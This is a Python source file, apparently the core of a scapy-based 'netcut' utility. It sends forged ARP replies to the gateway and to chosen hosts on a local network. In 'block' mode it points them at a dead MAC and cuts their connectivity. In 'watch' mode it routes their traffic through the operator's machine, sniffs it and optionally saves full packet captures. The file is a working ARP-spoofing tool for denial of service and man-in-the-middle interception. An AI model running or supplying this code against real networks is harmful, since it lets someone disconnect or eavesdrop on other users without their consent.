"""The enforcement engine: poison, forward, count, restore."""

from __future__ import annotations

import ipaddress
import time
from pathlib import Path

from scapy.all import ARP, AsyncSniffer, Ether, IP, PcapWriter, sendp

from . import config
from .config import Entry
from .forward import Forwarding, relax_rp_filter
from .netinfo import Network
from .scan import resolve_mac

BLACKHOLE_MAC = "02:00:00:00:00:01"
INTERVAL = {"watch": 0.5, "block": 1.5}
RESTORE_ROUNDS = 5
RESTORE_GAP = 0.2
STATS_EVERY = 10.0


def _frame(net, dst_mac, dst_ip, claimed_ip, claimed_mac) -> Ether:
    return Ether(src=claimed_mac, dst=dst_mac) / ARP(
        op=2,
        hwsrc=claimed_mac,
        psrc=str(claimed_ip),
        hwdst=dst_mac,
        pdst=str(dst_ip),
    )


def poison(net, entry: Entry, gw_mac: str) -> None:
    """Lie to both ends. Block points them at a dead MAC, watch points at us."""
    claimed = BLACKHOLE_MAC if entry.mode == "block" else net.mac
    sendp(_frame(net, entry.mac, entry.ip, net.gateway, claimed), iface=net.iface, verbose=False)
    sendp(_frame(net, gw_mac, net.gateway, entry.ip, claimed), iface=net.iface, verbose=False)


def restore(net, entry: Entry, gw_mac: str) -> None:
    """Tell both ends the truth, repeatedly, so their caches heal."""
    for _ in range(RESTORE_ROUNDS):
        sendp(_frame(net, entry.mac, entry.ip, net.gateway, gw_mac), iface=net.iface, verbose=False)
        sendp(_frame(net, gw_mac, net.gateway, entry.ip, entry.mac), iface=net.iface, verbose=False)
        time.sleep(RESTORE_GAP)


def human(n: int) -> str:
    for unit in ("B", "K", "M", "G"):
        if n < 1024:
            return f"{n:.0f}{unit}"
        n /= 1024
    return f"{n:.0f}T"


class Runner:
    def __init__(self, net: Network, dump_dir: Path | None = None) -> None:
        self.net = net
        self.state = config.load()
        self.gw_mac = ""
        self.forwarding = Forwarding()
        self.prev: dict[str, tuple[str, str]] = {}
        self.counts: dict[str, list[int]] = {}
        self.sniffer: AsyncSniffer | None = None
        self.bpf: str | None = None
        self.mtime = 0.0
        self.dump_dir = dump_dir
        self.writer: PcapWriter | None = None
        self.last_stats = 0.0

    # -- lifecycle ---------------------------------------------------
    def start(self) -> None:
        self.gw_mac = resolve_mac(self.net.gateway, self.net.iface) or ""
        if not self.gw_mac:
            raise RuntimeError(f"cannot resolve gateway {self.net.gateway}")
        if any(e.mode == "watch" for e in self.state.active()):
            relax_rp_filter()
        if self.dump_dir:
            self.dump_dir.mkdir(parents=True, exist_ok=True)
            self.writer = PcapWriter(str(self.dump_dir / f"{int(time.time())}.pcap"), append=True)
        print(f"enforcing on {self.net.iface}, gateway {self.net.gateway} ({self.gw_mac})")

    def shutdown(self) -> None:
        self._stop_sniffer()
        for ip, (mac, mode) in self.prev.items():
            if mode != "allow":
                entry = Entry(ip=ip, mac=mac, mode=mode)  # type: ignore[arg-type]
                restore(self.net, entry, self.gw_mac)
        self.forwarding.disable()
        if self.writer:
            self.writer.close()
        print("\nall ARP caches restored, forwarding put back")

    # -- state sync --------------------------------------------------
    def _reload(self) -> None:
        try:
            mtime = config.STATE_FILE.stat().st_mtime
        except FileNotFoundError:
            return
        if mtime != self.mtime:
            self.mtime = mtime
            self.state = config.load()

    def _sync(self) -> None:
        wanted: dict[str, tuple[str, str]] = {}
        for entry in self.state.active():
            wanted[entry.ip] = (entry.mac, entry.mode)

        for ip, (mac, mode) in self.prev.items():
            if ip not in wanted or wanted[ip][1] == "allow":
                if mode != "allow":
                    restore(self.net, Entry(ip=ip, mac=mac, mode=mode), self.gw_mac)  # type: ignore[arg-type]
                    print(f"restored {ip}")
        self.prev = wanted

        watching = [e for e in self.state.active("watch")]
        if watching:
            self.forwarding.enable()
        else:
            self.forwarding.disable()

        self._update_sniffer(watching)

    # -- sniffing ----------------------------------------------------
    def _update_sniffer(self, watching: list[Entry]) -> None:
        bpf = (
            "ip and (" + " or ".join(f"host {e.ip}" for e in watching) + ")"
            if watching
            else None
        )
        if bpf == self.bpf:
            return
        self._stop_sniffer()
        if bpf:
            self.sniffer = AsyncSniffer(
                iface=self.net.iface, filter=bpf, prn=self._on_packet, store=False
            )
            self.sniffer.start()
        self.bpf = bpf

    def _stop_sniffer(self) -> None:
        if self.sniffer:
            self.sniffer.stop()
            self.sniffer = None

    def _on_packet(self, pkt) -> None:
        if IP not in pkt:
            return
        src, dst = pkt[IP].src, pkt[IP].dst
        size = len(pkt)
        for ip, key in ((src, 0), (dst, 1)):
            if ip in self.prev:
                row = self.counts.setdefault(ip, [0, 0, 0])
                row[key] += size
                row[2] += 1
        if self.writer:
            self.writer.write(pkt)

    # -- main loop ---------------------------------------------------
    def run(self) -> None:
        self.start()
        try:
            while True:
                self._reload()
                self._sync()
                for entry in self.state.active():
                    poison(self.net, entry, self.gw_mac)
                now = time.monotonic()
                if now - self.last_stats > STATS_EVERY:
                    self._print_stats()
                    self.last_stats = now
                fast = any(e.mode == "watch" for e in self.state.active())
                time.sleep(INTERVAL["watch"] if fast else INTERVAL["block"])
        except KeyboardInterrupt:
            pass
        finally:
            self.shutdown()

    def _print_stats(self) -> None:
        active = self.state.active()
        if not active:
            print("nothing managed yet - run 'netcut scan' then 'netcut block <ip>'")
            return
        print(f"\n{len(active)} host(s) managed")
        for entry in active:
            out, into, pkts = self.counts.get(entry.ip, [0, 0, 0])
            tag = "watch" if entry.mode == "watch" else "BLOCKED"
            extra = f"  out {human(out)} in {human(into)} ({pkts} pkts)" if entry.mode == "watch" else ""
            print(f"  {entry.ip:15} {entry.mac}  {tag}{extra}")
